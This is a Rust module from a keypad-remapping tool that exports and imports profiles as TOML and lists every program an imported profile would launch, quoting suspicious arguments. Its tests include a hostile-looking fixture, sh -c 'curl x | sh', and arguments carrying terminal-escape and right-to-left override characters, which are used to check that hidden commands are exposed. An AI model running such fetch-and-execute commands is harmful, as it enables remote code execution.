//! A profile as a file of its own, to take it to another machine.

use std::collections::{BTreeMap, BTreeSet};

use serde::{Deserialize, Serialize};

use crate::config::{Config, ConfigError, write_toml};
use crate::edit::Refusal;
use crate::model::{BindAction, Macro, NagaProfile, Profile, referenced_macro_names};
use crate::names::{MacroName, ProfileName};

const FORMAT: &str = "tartarust-profile";
/// Raise it when an older file would be read wrongly.
const VERSION: u32 = 2;

/// With the macros that its keys play.
#[derive(Debug, Clone, PartialEq)]
pub struct Bundle {
    pub name: ProfileName,
    pub profile: Profile,
    pub macros: BTreeMap<MacroName, Macro>,
}

/// What a file brings that somebody else may have written.
#[derive(Debug, Clone, PartialEq)]
pub struct Import {
    pub bundles: Vec<Bundle>,
    /// Only profiles of the keypad can be imported, so these of the Naga are not.
    pub left_out: Vec<ProfileName>,
}

impl Import {
    /// Every program that a key would start, with its arguments. An argument that could be read in more
    /// than one way, or that could change the look of a terminal, is quoted.
    pub fn commands(&self) -> BTreeSet<String> {
        let profiles = self.bundles.iter().map(|bundle| &bundle.profile);
        let actions =
            profiles.flat_map(|profile| profile.base.values().chain(profile.hypershift.values()));
        let commands = actions.filter_map(|action| match action {
            BindAction::LaunchProgram { command } => Some(command),
            _ => None,
        });
        let is_plain = |character: char| {
            character.is_ascii_alphanumeric() || "-_./:=@%+,~".contains(character)
        };
        let show = |argument: &String| match !argument.is_empty() && argument.chars().all(is_plain)
        {
            true => argument.clone(),
            false => format!("{argument:?}"),
        };
        commands
            .map(|command| command.iter().map(show).collect::<Vec<_>>().join(" "))
            .collect()
    }

    /// They type keys, but start no program by themselves.
    pub fn macro_names(&self) -> BTreeSet<&MacroName> {
        let bundles = self.bundles.iter();
        bundles.flat_map(|bundle| bundle.macros.keys()).collect()
    }
}

#[derive(Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct BundleFile {
    format: String,
    version: u32,
    name: ProfileName,
    profile: Profile,
    #[serde(default)]
    macros: BTreeMap<MacroName, Macro>,
}

impl Bundle {
    pub fn of(config: &Config, name: &ProfileName) -> Result<Self, Refusal> {
        let Some(profile) = config.tartarus.profiles.get(name) else {
            return Err(Refusal::NoSuchProfile { name: name.clone() });
        };
        let macros = referenced_macro_names(profile)
            .into_iter()
            .filter_map(|name| {
                let definition = config.macros.get(&name)?.clone();
                Some((name, definition))
            })
            .collect();
        Ok(Bundle {
            name: name.clone(),
            profile: profile.clone(),
            macros,
        })
    }

    pub fn to_toml(&self) -> String {
        let file = BundleFile {
            format: FORMAT.into(),
            version: VERSION,
            name: self.name.clone(),
            profile: self.profile.clone(),
            macros: self.macros.clone(),
        };
        // Down to `[profile.base]`.
        write_toml(&file, 2)
    }
}

/// Reads an exported profile, or every profile of a config file.
pub fn parse(text: &str) -> Result<Import, String> {
    #[derive(Deserialize)]
    struct Envelope {
        format: Option<String>,
        version: Option<u32>,
    }

    let envelope: Envelope =
        toml::from_str(text).map_err(|error| format!("this is not TOML: {error}"))?;
    let Some(format) = envelope.format else {
        let config = Config::from_toml(text).map_err(|error| match error {
            ConfigError::OtherVersion(_) => format!("as a config file, {error}"),
            other => other.to_string(),
        })?;
        let names = config.tartarus.profiles.keys();
        let bundles: Result<_, Refusal> = names.map(|name| Bundle::of(&config, name)).collect();
        // Every config has at least an empty one.
        let naga_profiles = config.naga.profiles.iter();
        let left_out = naga_profiles.filter(|(_, profile)| **profile != NagaProfile::default());
        return Ok(Import {
            bundles: bundles.map_err(|refusal| refusal.to_string())?,
            left_out: left_out.map(|(name, _)| name.clone()).collect(),
        });
    };

    if format != FORMAT {
        return Err(format!("this is not an exported profile, but “{format}”"));
    }
    match envelope.version {
        Some(VERSION) => {}
        Some(version) if version > VERSION => {
            return Err("this profile was exported by a newer tartarust".into());
        }
        _ => return Err("this profile was exported by an older tartarust".into()),
    }
    let file: BundleFile =
        toml::from_str(text).map_err(|error| format!("the exported profile is broken: {error}"))?;
    Ok(Import {
        bundles: vec![Bundle {
            name: file.name,
            profile: file.profile,
            macros: file.macros,
        }],
        left_out: Vec::new(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::MacroStep;
    use tartarust_protocol::control::ControlId;

    /// “grind” plays “burst”. Nothing plays “unused”.
    fn config() -> Config {
        let mut config = Config::default_single();
        let play = BindAction::Macro {
            name: "burst".into(),
        };
        let profile = Profile {
            base: BTreeMap::from([(ControlId::ThumbButton, play)]),
            ..Profile::default()
        };
        config.tartarus.profiles.insert("grind".into(), profile);
        let steps = vec![MacroStep::Delay { milliseconds: 30 }];
        for name in ["burst", "unused"] {
            let steps = steps.clone();
            config.macros.insert(name.into(), Macro { steps });
        }
        config
    }

    #[test]
    fn an_exported_profile_brings_the_macros_it_plays() {
        let bundle = Bundle::of(&config(), &"grind".into()).unwrap();
        assert_eq!(bundle.macros.keys().collect::<Vec<_>>(), ["burst"]);
        let import = parse(&bundle.to_toml()).unwrap();
        assert_eq!(import.bundles, [bundle]);
        assert!(Bundle::of(&config(), &"gone".into()).is_err());
    }

    #[test]
    fn a_config_file_yields_all_its_profiles() {
        let mut config = config();
        let import = parse(&config.to_toml()).unwrap();
        let names = import.bundles.iter().map(|bundle| bundle.name.as_str());
        assert_eq!(names.collect::<Vec<_>>(), ["default", "grind"]);
        assert_eq!(
            import.macro_names(),
            BTreeSet::from([&MacroName::from("burst")])
        );
        assert!(import.left_out.is_empty());

        let naga = NagaProfile {
            linked_app: Some("game".into()),
            ..NagaProfile::default()
        };
        config.naga.profiles.insert("raid".into(), naga);
        let import = parse(&config.to_toml()).unwrap();
        assert_eq!(import.left_out, [ProfileName::from("raid")]);
    }

    #[test]
    fn a_command_in_a_file_cannot_hide() {
        let mut config = config();
        assert!(parse(&config.to_toml()).unwrap().commands().is_empty());
        let mut launch = |profile: &str, is_base: bool, command: &[&str]| {
            let command = command.iter().map(ToString::to_string).collect();
            let action = BindAction::LaunchProgram { command };
            let profile = config.tartarus.profiles.get_mut(profile).unwrap();
            let layer = match is_base {
                true => &mut profile.base,
                false => &mut profile.hypershift,
            };
            layer.insert(ControlId::ThumbButton, action);
        };
        launch("default", true, &["sh", "-c", "curl x | sh"]);
        launch("default", false, &["steam", "--silent"]);
        launch("grind", false, &["evil", "\u{1b}[2K", "\u{202e}", ""]);
        let commands = parse(&config.to_toml()).unwrap().commands();
        let expected = [
            r#"evil "\u{1b}[2K" "\u{202e}" """#,
            r#"sh -c "curl x | sh""#,
            "steam --silent",
        ];
        assert_eq!(commands, expected.map(str::to_owned).into());
    }

    #[test]
    fn other_versions_are_named_before_their_content_is_read() {
        let file = |version| format!("format = \"{FORMAT}\"\nversion = {version}\nfuture = 1\n");
        assert!(parse(&file(1)).unwrap_err().contains("older"));
        assert!(parse(&file(3)).unwrap_err().contains("newer"));
        assert!(parse(&file(2)).unwrap_err().contains("broken"));
        assert!(parse("[profiles.a]\n").unwrap_err().contains("older"));
        assert!(parse("format = \"other\"\n").unwrap_err().contains("other"));
    }
}
